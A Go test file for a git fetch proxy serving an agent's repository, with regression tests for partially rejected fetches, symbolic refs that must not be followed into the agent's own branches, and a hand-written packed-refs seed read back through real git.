// advanceUpstream adds a commit to main and publishes it, returning the new tip.
func (w *realGitFetchWorld) advanceUpstream(message string) string {
	content, err := os.ReadFile(filepath.Join(w.seed, "a.txt"))
	if err != nil {
		content = nil
	}
	if err := os.WriteFile(filepath.Join(w.seed, "a.txt"),
		append(content, []byte(message+"\n")...), 0o644); err != nil {
		panic(err)
	}
	w.mustGit(w.seed, "commit", "-qam", message)
	return w.mustGit(w.seed, "rev-parse", "HEAD")
}

// fetchArgs builds the argv the fetch handler would, plus the one relaxation a
// local fixture remote needs. `protocol.file.allow=always` is appended AFTER
// the pins, where a last-wins key overrides them.
func (w *realGitFetchWorld) fetchArgs(branch string, tags, prune bool) []string {
	args := []string{"-c", "protocol.file.allow=always",
		"fetch", gitProxyUploadPack, "--no-recurse-submodules"}
	if prune {
		args = append(args, "--prune")
	}
	args = append(args, "--", "file://"+w.upstream)
	return append(args, fetchRefspecs("origin", branch, tags)...)
}

// TestRealGit_FetchImportsTheRefsThatLandedWhenOthersAreRejected is the
// regression for a failure mode that looks like nothing going wrong.
//
// `git fetch` exits 1 when it rejects SOME ref updates while the rest landed,
// and the proxy's `--tags` refspec is deliberately unforced — so a tag the
// agent already holds at a different commit produces exactly that. Treating any
// non-zero exit as "nothing to import" stranded every branch that really did
// move, on every subsequent fetch, while handing the agent a summary that said
// they had moved. The summary would then be a statement about the transfer
// directory rather than about the agent's repository, which is worse than a
// plain failure because the agent acts on it.
func TestRealGit_FetchImportsTheRefsThatLandedWhenOthersAreRejected(t *testing.T) {
	w := newRealGitFetchWorld(t)
	agent, mustGit := w.agent, w.mustGit
	ctx := context.Background()

	// The agent holds v1 at the first commit. Upstream moves both main and v1
	// on, so the fetch has one update to make and one tag it must refuse.
	mustGit(agent, "tag", "v1", w.first)
	second := w.advanceUpstream("two")
	mustGit(w.seed, "tag", "-f", "v1")
	mustGit(w.seed, "-c", "protocol.file.allow=always", "push", "-q", "--force",
		w.upstream, "main:main", "v1")

	s := w.session
	xfer, fault := newGitProxyXfer(ctx, s, xferShareObjects)
	require.Nil(t, fault, "%+v", fault)
	defer xfer.cleanup()
	require.Nil(t, xfer.seedRefs(ctx, s, "origin"))

	res, err := xfer.git(ctx, s, w.fetchArgs("", true, false)...)
	require.NoError(t, err)
	// The fixture is only meaningful if git really does report this as a
	// failure while having updated the other ref.
	require.NotEqualf(t, 0, res.ExitCode,
		"expected a partial rejection; git said: %s", res.Stderr)
	require.Contains(t, res.Stderr, "would clobber existing tag")

	imported, fault := xfer.importRefs(ctx, s, "origin", false)
	require.Nil(t, fault, "%+v", fault)
	require.Equalf(t, 0, imported.ExitCode, "the import must apply: %s", imported.Stderr)
	assert.Equal(t, 1, imported.Updated)

	assert.Equal(t, second, mustGit(agent, "rev-parse", "refs/remotes/origin/main"),
		"the branch that DID update must reach the agent's repository")
	assert.Equal(t, w.first, mustGit(agent, "rev-parse", "refs/tags/v1^{commit}"),
		"the tag git refused to clobber must be left exactly as it was")
}

// TestRealGit_FetchImportDoesNotFollowASymrefIntoTheAgentsBranches is the
// regression for the `--no-deref` flag.
//
// `git fetch` updates remote-tracking refs with REF_NO_DEREF; an import that
// omitted it followed a SYMBOLIC ref planted at refs/remotes/<name>/<branch>
// and landed on whatever it pointed at — and the expected-value check followed
// it too, so the compare-and-swap the import rests on did not stop it.
//
// The agent has to plant the symref itself, so this is not a credential or
// isolation break. It is still the one way a proxied fetch could destroy the
// agent's own work, which every other part of this design promises it cannot.
func TestRealGit_FetchImportDoesNotFollowASymrefIntoTheAgentsBranches(t *testing.T) {
	w := newRealGitFetchWorld(t)
	agent, git, mustGit := w.agent, w.git, w.mustGit
	ctx := context.Background()

	// A branch of the agent's own, and a symref aimed at it wearing the name of
	// a branch upstream is about to advertise.
	mustGit(agent, "branch", "keep-me", w.first)
	mustGit(agent, "symbolic-ref", "refs/remotes/origin/side", "refs/heads/keep-me")
	second := w.advanceUpstream("two")
	mustGit(w.seed, "-c", "protocol.file.allow=always", "push", "-q", w.upstream, "main:side")

	s := w.session
	xfer, fault := newGitProxyXfer(ctx, s, xferShareObjects)
	require.Nil(t, fault, "%+v", fault)
	defer xfer.cleanup()
	require.Nil(t, xfer.seedRefs(ctx, s, "origin"))

	res, err := xfer.git(ctx, s, w.fetchArgs("", false, false)...)
	require.NoError(t, err)
	require.Equalf(t, 0, res.ExitCode, "fetch: %s", res.Stderr)

	imported, fault := xfer.importRefs(ctx, s, "origin", false)
	require.Nil(t, fault, "%+v", fault)
	// Either outcome is acceptable — the update may land on the symref itself
	// or be refused — as long as it does not reach through. What must never
	// happen is the branch moving.
	if imported.ExitCode == 0 {
		assert.Equal(t, second, mustGit(agent, "rev-parse", "refs/remotes/origin/side"))
	}
	assert.Equal(t, w.first, mustGit(agent, "rev-parse", "refs/heads/keep-me"),
		"the import must not follow a symref into the agent's own branches")
	_, err = git(agent, "cat-file", "-e", second)
	assert.NoError(t, err, "the objects still landed; only the ref write was contained")
}

// TestRealGit_FetchSeedIsReadableByGit pins the one thing seedRefs does by
// writing a file instead of running git: the `packed-refs` format.
//
// It is written without a traits header on purpose — claiming `peeled` or
// `fully-peeled` would promise peel lines for annotated tags that are not
// there — and git is expected to sort an unsorted file for itself. Both of
// those are properties of git's reader rather than of this code, so they are
// asserted against a real one.
func TestRealGit_FetchSeedIsReadableByGit(t *testing.T) {
	gitPath := gitAvailable(t)
	work, _ := realGitRepo(t, gitPath)
	home := filepath.Dir(work)
	t.Setenv("HOME", home)

	head := func(dir string, args ...string) string {
		t.Helper()
		c := exec.Command(gitPath, args...)
		c.Dir = dir
		c.Env = realGitEnv(home)
		out, err := c.CombinedOutput()
		require.NoErrorf(t, err, "git %s: %s", strings.Join(args, " "), out)
		return strings.TrimSpace(string(out))
	}
	sha := head(work, "rev-parse", "HEAD")
	// Deliberately out of alphabetical order, and an annotated tag among them.
	head(work, "update-ref", "refs/remotes/origin/zulu", sha)
	head(work, "update-ref", "refs/remotes/origin/alpha", sha)
	head(work, "tag", "-a", "v9", "-m", "v9")

	ctx := context.Background()
	hooksDir := filepath.Join(home, "no-hooks")
	require.NoError(t, os.MkdirAll(hooksDir, 0o700))
	s := &gitProxySession{
		gitPath:  gitPath,
		repoRoot: work,
		pins:     gitProxyConfigPins(hooksDir, "ssh -o BatchMode=yes", nil),
	}
	xfer, fault := newGitProxyXfer(ctx, s, xferShareObjects)
	require.Nil(t, fault, "%+v", fault)
	defer xfer.cleanup()
	require.Nil(t, xfer.seedRefs(ctx, s, "origin"))

	// Read back through git, from the transfer directory, exactly as the fetch
	// and the import do.
	refs, fault := listMirroredRefs(ctx, xfer.runner(s), refTransferPatterns("origin")...)
	require.Nil(t, fault, "%+v", fault)
	names := map[string]string{}
	for _, ref := range refs {
		names[ref.Name] = ref.OID
	}
	assert.Equal(t, sha, names["refs/remotes/origin/alpha"])
	assert.Equal(t, sha, names["refs/remotes/origin/zulu"])
	assert.Contains(t, names, "refs/tags/v9", "an annotated tag must survive the seed")

	// The agent's own branch rides in the have-namespace, where no refspec
	// points and --prune therefore never looks.
	haveRefs, fault := listNegotiationRefs(ctx, xfer.runner(s),
		strings.TrimSuffix(haveRefNamespace, "/"))
	require.Nil(t, fault, "%+v", fault)
	require.Len(t, haveRefs, 1)
	assert.Equal(t, haveRefNamespace+"heads/feat", haveRefs[0].Name)
	assert.Equal(t, sha, haveRefs[0].OID)
}
